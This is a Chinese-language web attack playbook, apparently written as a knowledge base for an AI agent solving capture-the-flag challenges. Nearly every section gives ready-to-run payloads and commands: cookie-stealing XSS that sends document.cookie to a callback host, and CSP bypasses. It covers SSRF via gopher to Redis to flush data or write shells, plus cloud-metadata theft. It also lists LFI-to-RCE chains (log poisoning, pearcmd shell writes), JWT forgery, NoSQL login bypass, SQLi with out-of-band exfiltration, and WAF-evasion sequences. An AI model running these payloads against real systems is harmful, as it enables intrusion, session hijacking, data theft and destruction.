# Web 渗透模式手册（web_patterns）

本手册供 `search_docs` 按需检索，覆盖 Web 接口枚举、CLI 规范与注入/越权标准化排查顺序。每条自成一段，可直接执行。

## 接口枚举与 ffuf 规范（ffuf enumeration）
目录/参数枚举统一走 `bash_exec` 调 `ffuf`，字典 `/app/wordlists/common_web.txt`（约 3000 行，覆盖常见 API 路径、管理后台、备份文件与查询参数）。规范参数：`ffuf -u http://TARGET/FUZZ -w /app/wordlists/common_web.txt -t 20 -maxtime 25 -mc 200,204,301,302,307,401,403,405 -s`。铁律：`-t ≤ 25`、`-maxtime ≤ 25`（适配 bash_exec 30s 默认超时）；软 404 场景加 `-ac` 自动校准；参数爆破加 `-fs <基准大小>` 过滤；响应大时优先 `-mc` 白名单。前端路由从 JS 抓：`curl -s <js> | grep -oE '"/[a-zA-Z0-9_/.-]+"'`。

## sqlmap 非交互快检约束（sqlmap batch constraints）
注入快检必须 `--batch` 且严格限速：`sqlmap -u "http://TARGET/item?id=1" --batch --threads=3 --level=2 --risk=1 --timeout=8 --retries=1 --time-sec=2 --flush-session --technique=BEU`。铁律：严禁省略 `--batch`（交互式会挂死）；`--threads ≤ 5`；禁止无目标的全库 dump（超 120s 被进程组强杀）；拿到库名/表名后定向 `--tables` / `--dump -T users --stop=10`。盲注优先自写 `python_exec` 二分脚本（`save_name` 复用），比 sqlmap 更省轮次。

## batch_probe 批量探测原语（batch_probe fuzz_payloads race_burst）
多载荷差异探测首选 `batch_probe(action="fuzz_payloads", url="...", payloads=[20~30 个变体], session_name="已登录罐")`：支持 `{FUZZ}` 占位与 `param_name`+`param_in`（query/form/json/header/path）注入位，一次并发测完并按「状态码/长度/location/特征」自动聚类（≤8 种长度时精确聚类，否则 100 字节分桶），回显含 Flag 会直接报 `[FLAG_HIT]`；完整明细落 `[full_log_path]` 可 `code_inspect read_lines` 精读。竞态并发首选 `batch_probe(action="race_burst", url="...", burst=20, session_name=...)`：同步屏障齐射 ≤30 请求，输出状态分布与差异组（G1..G6），异常长度组即竞态命中点。两者均自动复用 `http_client` 同名 `session_name` Cookie——黑板 `auth_sessions` 已有罐时直接传，不重复登录。

## SQLi 盲注二分提取（SQLi blind binary search）
判 oracle 类型（报错/布尔/延时）后，`python_exec` 用 httpx AsyncClient 按 ASCII 32-126 折半逐字符提取（每字符约 7 请求），脚本 `save_name` 存入 custom_scripts_dir 跨题复用；禁止逐轮手猜。Allowlist/WAF 绕过按序轮换：URL 编码 → 双重 URL 编码 → `/**/` 注释插值 → 大小写混写 → 等价函数（`MID/SUBSTR/LEFT`）→ HPP 参数污染（`?id=1&id=1'`）→ chunked 分块。

## JWT 鉴权测试顺序（JWT auth testing）
`python_exec` + pyjwt 免验解码 Header/Payload；依次验证：`alg=none` 空签名、RS256→HS256 公钥混淆、`kid` 路径穿越（`../../dev/null` 空密钥）、`jku`/`x5u` 注入（配 `callback_listener` 验证回连）、弱密钥词表爆破。命中后换角色 claim 重放全部路由。

## 模板注入与反序列化（SSTI deserialization）
SSTI 探测载荷：`{{7*7}}` / `${7*7}` / `<%=7*7%>` / `#{7*7}` 定引擎（Jinja2/Twig/Freemarker/Pug/ERB），沙箱过滤用 `attr()` / `request.args` / `__globals__` 间接属性访问。反序列化按报错/头定栈：PHP 检查 `unserialize()` / `phar://` 包装器（`python_exec` 生成精确长度 `O:ClassName:...` 串，注意私有属性 `\x00ClassName\x00prop` 需 URL 编码）；Python 检测 Base64 `gASV...` pickle 魔数与 `yaml.load` 不安全调用；Java 关注 ysoserial gadget 链特征。

## SSRF XXE 盲 XSS 外带验证（OOB callback_listener）
盲打外带统一流程：`callback_listener(action="start")` 获取可达回调 URL → 注入 payload（SSRF 打内网/元数据、XXE 带外实体、XSS `fetch('http://<回调>/c?d='+encodeURIComponent(document.cookie))`）→ `callback_listener(action="poll")` 收证据。DOM XSS 与管理员 Bot 场景优先 `browser_inspect`（`navigate`+`js_expr`）确认真实 DOM 与 Cookie。

## 权限越界与业务逻辑（IDOR business logic）
多角色 `http_client` `session_name` 罐（`user`/`admin` 各一）交叉重放：换 id/角色/对象引用测水平→垂直越权；业务逻辑测负数、跳步、改价改量；并发竞争用 `python_exec` AsyncClient/多线程打双花/限购/TOCTOU。每个端点登记黑板 `target`（`surface_type=http_route`，`untested→probing→exploited|dead`）。

## 多 Flag 节奏（multi-flag rhythm）
`PARTIAL FLAG ACCEPTED` 表示还有 Flag：子域、其他角色、管理面板、API 各自藏分；回黑板目标清单挑下一个未测节点；每发现用工具实证后才 `submit_flag`。

## 服务端 XSS 与校验 Bot 迭代绕过（XSS filter bypass bot iteration）
先判定场景再选武器：目标自带校验 Bot 且提交后直接回显「过滤提示/报错/Flag」→ 用 `batch_probe fuzz_payloads` 一次并发提交 20+ 标签与事件变体，按聚类结果定位存活上下文，再用 `http_client`/`python_exec` 逐轮精调——标签换型（`<script>`→`<img>`→`<svg>`→`<details open>`→`<math>`），事件属性换型（`onerror`→`onload`→`onanimationstart`→`ontoggle`），变形（大小写混排、双重 URL 编码、`<svg><script>` 嵌套、换行/制表符拆分 `<scr\tipt>`、编码字符集混淆），每次只改一个变量并对比回显差异；**不要盲目干等 `callback_listener`**。只有当场景是「外部 Admin Bot 访问你的链接」或「DOM XSS 需真实浏览器确认」时，才用 `callback_listener start` → 注入 `fetch('http://<回调>/c?d='+encodeURIComponent(document.cookie))` → `poll` 收 Cookie，DOM 场景配 `browser_inspect navigate` + `js_expr`（`document.cookie`）确认真实渲染与过滤结果。

## 文件包含 LFI 与上传伪协议联动（LFI upload chain pseudo-protocol）
相对深度探测：`../../../../etc/passwd` 逐级增减 `../` 层级观察报错变化；绝对路径被拒时改用相对穿越探针（`..//..//` 双重斜杠、`....//`）与常见 Web 路径锚点（`/var/www/html`、`/app`、`/proc/self/environ`、日志路径）确认读写边界。上传绕过按层推进：后缀白名单（双后缀 `.php.jpg`、`.pht`/`.phtml`、大小写、空格/点结尾）→ MIME 校验（改 `Content-Type`）→ 内容/魔数校验（PNG 头 + PHP 代码、`GIF89a` 前缀）。LFI 升级链：日志投毒（污染 User-Agent 后包含日志文件）→ `/proc/self/environ` → `php://filter/convert.base64-encode/resource=` 读源码 → `phar://` 反序列化；上传与包含联动时先确认上传文件的落盘路径与包含点的相对关系再组装利用。

## 隐藏入口快速枚举（hidden endpoints enumeration）
常规字典扫描之外的高命中顺序：① `robots.txt`、`sitemap.xml`；② 下载全部 JS 后 `grep -oE '"/[a-zA-Z0-9_/.-]+"'` 提取硬编码端点，同时看注释里的版本号/开发者提示/接口占位；③ 探测隐藏注册、密码重置、账号恢复参数（`?debug=`、`?source=`、`?backup=`、`?admin=`）；④ 检查 Cookie 字段签名与序列规律（Base64 序列化字段、递增 ID、可预测 token）用于伪造会话/越权；⑤ 备份文件族（`index.php.bak`、`.git/`、`www.zip`、`config.php~`）用 `ffuf` 常见后缀字典补充。这类隐藏入口常对应 Deprecated Developers / URL Bookmarks / Auth / Trading Platform 类题型的失分点。

## XSS CSP 策略绕过与 Bot 交互（XSS CSP bypass nonce hash jsonp base dom clobbering unsafe-eval）
触发指纹：响应头含 `Content-Security-Policy` 或控制台报 `Refused to execute inline script`（无 CSP 直接 XSS 免绕）。工具：`http_client`/`curl -sI` 抓头全文解析、`batch_probe fuzz_payloads` 扫变体、`callback_listener` 收外带、`browser_inspect navigate` 复现 Bot 渲染。按 `script-src` 缺口顺序突破：① `'unsafe-inline'` → 直接 `<script>`；② `'unsafe-eval'` → `<script>Function("alert(1)")()</script>` 或老版 `angular.js` `{{constructor.constructor('alert(1)')()}}` 配 `ng-app`；③ 白名单域（`cdn.jsdelivr.net`、`ajax.googleapis.com`、`www.google.com/complete/search`）→ JSONP 回调 `<script src="https://<域>/<path>?callback=alert(1)">`（可用 `ffuf` 枚举白名单域 JSONP 路径）；④ `nonce` 劫持 → 检查页面已带 `nonce=` 脚本或 `innerHTML` 同文档继承，`strict-dynamic` 配 `document.write('<script src=//<回调>>')`；⑤ `base-uri` 缺失 → `<base href="//<回调域>/">` 劫持相对脚本加载；⑥ DOM Clobbering → `<a id=x><a id=x name=y>` 或 `<form id=x><input name=id>` 劫持全局变量与 `getElementById`。外带统一 `callback_listener start` → `<img src="http://<回调>/c?d="+encodeURIComponent(document.cookie)>` → `poll`。成功：alert 回显、Bot 返回 Flag 或 `poll` 收到 Cookie；`Refused` 连续 3 变体无差异记 `dead`。

## NoSQL 与 MongoDB 注入盲注（NoSQL injection MongoDB $ne $regex $where blind auth bypass）
触发指纹：登录/查询接口吃 JSON body 或表单数组参数，报错含 `Mongo`/`Mongoose`/`$`，或 `username[$ne]=` 生效。入口探针：`batch_probe fuzz_payloads` 并发投 `{"$ne":""}`、`{"$gt":""}`、`{"$regex":".*"}`、`{"$where":"1==1"}`、登录绕过 `{"username":{"$ne":"x"},"password":{"$ne":"x"}}` 与表单 `username[$ne]=x&password[$ne]=x`；轮换 `param_in`（`json`/`form`/`query`）防单路解码遗漏。盲注用 `python_exec`（`save_name` 复用）：`$regex` 逐字符二分 `{"username":{"$regex":"^a"}}` → `^[abc]`（每字符 ≤5 请求）或 `$where` `{"$where":"this.password[0]=='a'"}`，按状态码/长度/回显词二值收敛。WAF 拦 `$` 时改 `%24ne`、Unicode `\u0024ne`、HPP `?username[$ne]=` 或 `$eq` 等价替换。登录后换 `role`/`isAdmin` claim 扫全路由，或以 `{"collection_name":{"$regex":"flag"}}` 探测目标集合。成功：绕过获非空 session/Flag 或逐字符布尔差异稳定；3 轮无差异排除 NoSQL 转 SQLi。

## SSRF 协议清单与内网指纹（SSRF gopher dict file protocols intranet fingerprint）
URL 可控入口（导入/预览/webhook/图片代理）先 `callback_listener start` → 外带 `http://<回调>/probe` 确认可达，再按协议降级链探测：`file:///etc/passwd`、`dict://127.0.0.1:6379/INFO`（Redis）、`gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a`（Redis 写 shell / cron）、`gopher` 打 FastCGI（`/var/run/php-fpm.sock` + FCGI 包构造）、`tftp://`、`jar:file://`（Java）。内网指纹按端口特征判服务：6379 Redis（`-ERR` 开头）、27017 Mongo（响应含 `It looks like`）、5432 Postgres、11211 Memcached（`STAT`）、9200 ES（`cluster_name`）。云元数据：`http://169.254.169.254/latest/meta-data/`（AWS）、`http://metadata.google.internal/computeMetadata/v1/`（需 `Metadata-Flavor: Google` 头，用重定向绕——SSRF 到 302 跳元数据）。绕 host 白名单：`0.0.0.0`、`[::]`、`127.1`、`127.0.0.1.nip.io`、DNS rebinding（`rebind.network`）、重定向 302 跳板。成功判定：poll 收到内网响应或元数据 token；host 校验无差异 3 变体记 `dead`。

## LFI 会话与进程描述符补链（LFI session upload_progress proc self fd pearcmd）
LFI 有包含点但无文件上传落盘路径时的补链顺序：① `php://filter/convert.base64-encode/resource=<文件>` 先读源码定位路径与过滤函数；② `/proc/self/environ`（User-Agent 塞 PHP 代码）与 `/proc/self/fd/N`（N=1~30 遍历，常见 5~12 为请求日志/access log 句柄）直接 RCE，用 `batch_probe fuzz_payloads` 并发枚举 fd；③ `session.upload_progress` 竞态包含：`http_client` 先 POST 带 `PHP_SESSION_UPLOAD_PROGRESS=<?php system('id');?>` 且并发上传（`race_burst` 或 `python_exec` 多线程），同时 LFI 点包含 `/tmp/sess_<PHPSESSID>`，session 文件在请求结束即清所以要同步打；④ `pearcmd.php`（`/usr/local/lib/php/pearcmd.php` 存在时）：`?+config-create+/<?=system('id')?>+/tmp/shell.php` 写文件后包含落盘 shell；⑤ 日志投毒：污染 `User-Agent` 后包含 `/var/log/nginx/access.log` 或 `/var/log/apache2/error.log`。成功判定：包含点回显命令输出或 shell 可访问；各链 3 次无果记 `dead` 换下一条。

## 时间盲注方言与自动化骨架（blind sqli time based sleep benchmark pg_sleep binary search）
延时 oracle 判定：`batch_probe fuzz_payloads` 并发投方言载荷观察耗时聚类——MySQL `SLEEP(5)`/`BENCHMARK(5000000,MD5(1))`、PostgreSQL `pg_sleep(5)`、MSSQL `WAITFOR DELAY '0:0:5'`、Oracle `dbms_pipe.receive_message(('a'),5)`、SQLite `randomblob(200000000)`；WAF 拦关键字用等价写法 `SLEEP(5)/*'/*x*/'*/`、`sleep(5)` 大小写、`sleep\0(5)`。自动化骨架（`python_exec`、`save_name` 复用）：httpx AsyncClient 单会话顺序测（延时函数禁并发，防干扰计时），每字符 ASCII 二分 7 请求，基线耗时先测 3 次取均值，`t>基线+4s` 判真；网络抖动大时改条件布尔盲注（回显差异）优先。无回显无延时的完全盲注走 `callback_listener` DNS/HTTP 外带（Windows `xp_dirtree '\\<回调>\a'`、MySQL `LOAD_FILE(CONCAT('\\\\',(SELECT pwd),'.<回调>\\x'))` 需 SMB，Linux 环境用 `INTO OUTFILE` 写到可 HTTP 读路径）。成功判定：耗时差异稳定可提取数据；3 轮计时无规律排除改布尔。

## XSS Bot 判定信号与场景判别（xss bot detection signals callback echo）
先判场景再选武器，信号清单：① 题面文字「管理员会查看/review/report 你的提交」→ 外部 Admin Bot 访问你的链接 → `callback_listener start` 收 Cookie，URL 里带 `?q=<payload>`；② 提交后直接回显「过滤提示/报错/Flag」→ 服务端校验 Bot → `batch_probe fuzz_payloads` 并发变体聚类，**不要干等回调**；③ 页面有 meta refresh / 定时 `/api/report` 轮询 → Bot 会自动扫你注入的内容 → 两种打法都通；④ DOM XSS（payload 只在浏览器端进 sink，服务端不处理）→ 必须 `browser_inspect navigate` + `js_expr` 实测渲染。判定信号：`callback_listener poll` 收到带 `d=` Cookie 参数的 GET 即外带成功；Bot 不主动访问时检查 URL 是否需 `URL 编码` 后仍可达、CSP 是否挡了 `img` 外链（改用 `fetch`/`location=`）。Flag 判定：Cookie 里截取、或 Bot 二次访问注入页回显。停损：外部 Bot 场景 3 分钟 poll 无回访 → 换外带协议（img→fetch→location）、换注入位（ref→body→url）；服务端场景连续 2 轮聚类无存活组记 `rule_out`。
